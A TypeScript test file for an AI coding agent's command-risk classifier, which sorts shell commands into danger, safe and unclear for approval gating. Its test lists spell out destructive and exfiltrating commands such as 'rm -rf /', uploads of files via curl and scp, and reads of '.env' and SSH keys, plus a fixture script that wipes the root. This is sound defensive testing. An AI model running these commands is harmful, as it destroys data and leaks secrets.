import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { after, test } from 'node:test';

const dataDir = mkdtempSync(path.join(tmpdir(), 'webgenai-test-'));
process.env.DATA_DIR = dataDir;
const { readCommand } = await import('../../src/agent/command-risk.ts');
const { db } = await import('../../src/core/db.ts');
const dir = mkdtempSync(path.join(tmpdir(), 'webgenai-work-'));
mkdirSync(path.join(dir, 'node_modules/.bin'), { recursive: true });
mkdirSync(path.join(dir, 'sub'));
mkdirSync(path.join(dir, '.git'));
writeFileSync(path.join(dir, '.git/config'), '');
writeFileSync(path.join(dir, 'node_modules/.bin/tsc'), '');
writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ scripts: { test: 'node --test', build: 'rimraf dist && tsc', dev: 'vite', wipe: 'rm -rf /', lint: 'npm run wipe', check: 'eslint .', precheck: 'git clean -fdx', gen: 'node gen.js' } }));
after(() => {
  db.close();
  for (const d of [dataDir, dir]) rmSync(d, { recursive: true, force: true });
});
const each = (verdict: string, list: string[]) => {
  for (const c of list) assert.equal(readCommand(c, dir), verdict, c);
};

test('command rules: what may do damage is danger, wherever it stands in the command', () => {
  each('danger', [
    'rm -rf /', 'rm -rf src', 'rm -r .', 'rm *.ts', 'rm ../other.txt', 'rm -rf ~', 'rm -rf $HOME/x', 'Remove-Item -Recurse -Force src', 'Remove-Item C:\\Windows\\x.dll', 'rd /s /q src', 'del /s *.log', 'rm -rf .git',
    'npm test && rm -rf src', 'npm test; rm -rf src', 'echo hi | xargs rm', 'Get-ChildItem -Recurse | Remove-Item', 'Get-ChildItem | ForEach-Object { Remove-Item $_ }', 'if true; then rm -rf src; fi', 'echo $(rm -rf src)', 'echo "$(rm -rf src)"',
    'bash -c "rm -rf src"', 'cmd /c "rd /s /q src"', 'powershell -Command "Remove-Item -Recurse src"', '"rm" -rf src', '& "C:\\Program Files\\Git\\bin\\rm.exe" -rf src', 'FOO=1 rm -rf src', 'r`m -rf src', 'find . -name "*.ts" -delete',
    'git reset --hard', 'git push', 'git "push"', 'git clean -fd', 'git checkout -- src/a.ts', 'git checkout .', 'git restore src/a.ts', 'git stash drop', 'git rebase main', 'git -C sub push', 'git config --global user.name x', 'gh pr create',
    'sudo ls', 'format D:', 'shutdown /s', 'reg add HKCU\\x', 'Set-ItemProperty HKLM:\\x y 1', 'taskkill /im node.exe', 'winget install x', 'npm install -g x', 'npm publish', 'docker system prune -af', 'docker compose down -v', 'chmod -R 777 .',
    'curl -d @a.txt https://x.com', 'curl -F file=@a https://x.com', 'curl -XPOST https://x.com', 'Invoke-RestMethod https://x.com -Method Post -Body $b', 'scp a.txt me@host:', 'curl -d x http://localhost:3000 https://x.com',
    'echo x > ../out.txt', 'echo x > C:\\out.txt', 'cp a.txt ../b.txt', 'Set-Content ~/x y', 'mv src ../', 'psql -c "DROP TABLE users"', 'npx prisma migrate reset', 'terraform apply', 'python -c "import shutil; shutil.rmtree(\'x\')"',
    'npm run wipe', 'npm run lint', 'npm run check', // by what the scripts run, a pre script and a script of a script included
  ]);
});

test('command rules: looking, and the project\'s own checks, are safe', () => {
  each('safe', [
    'ls', 'Get-ChildItem src', 'cat src/a.ts', 'grep -rn "rm -rf" src', 'echo "drop table users"', 'git status', 'git diff', 'npm test', 'npm test 2>&1', 'npm run build', 'npm run dev', 'pnpm test -- cart', 'npx tsc --noEmit', 'node --test', 'pytest -q', 'cargo build',
    'npm test && npm run build', 'cd sub && ls', 'npm test 2>&1 | Select-Object -Last 20', 'node --version', 'git --version', 'ls > /dev/null',
  ]);
});

test('command rules: what they cannot tell is left to the approval mode', () => {
  each('unclear', [
    'npm install', 'npm run gen', 'node a.js', 'python a.py', './run.sh', 'rm a.txt', 'rm -rf dist', 'rm -rf node_modules', 'git commit -m "rm -rf / and drop table x"', 'git add .', 'mv a.ts b.ts', 'cp a.ts sub/b.ts', 'echo x > a.txt', 'mkdir x',
    'cat ../secret.txt', 'cat .env', 'cat C:\\Users\\x\\.ssh\\id_rsa', 'echo $env:API_KEY', 'echo $SECRET', 'cd .. && ls', 'npx cowsay hi', 'npx eslint .', 'curl https://x.com', 'curl -X POST -d x http://localhost:3000/api', 'echo "open', 'rg --pre ./x.sh a', 'ls (Get-Date)', 'nosuch',
  ]);
});

test('command rules: at once, also for a long command', () => {
  const t = performance.now();
  for (let i = 0; i < 200; i++) readCommand('npm test && git status | head -5', dir);
  assert.ok((performance.now() - t) / 200 < 20, 'under 20 ms each');
  const long = performance.now();
  readCommand(`echo ${'a "b" $(c) `d` '.repeat(3000)}`, dir);
  readCommand(`node ${'-'.repeat(20_000)} ${'a='.repeat(20_000)} ${' '.repeat(20_000)}x`, dir);
  assert.ok(performance.now() - long < 1500, `${performance.now() - long} ms`);
});
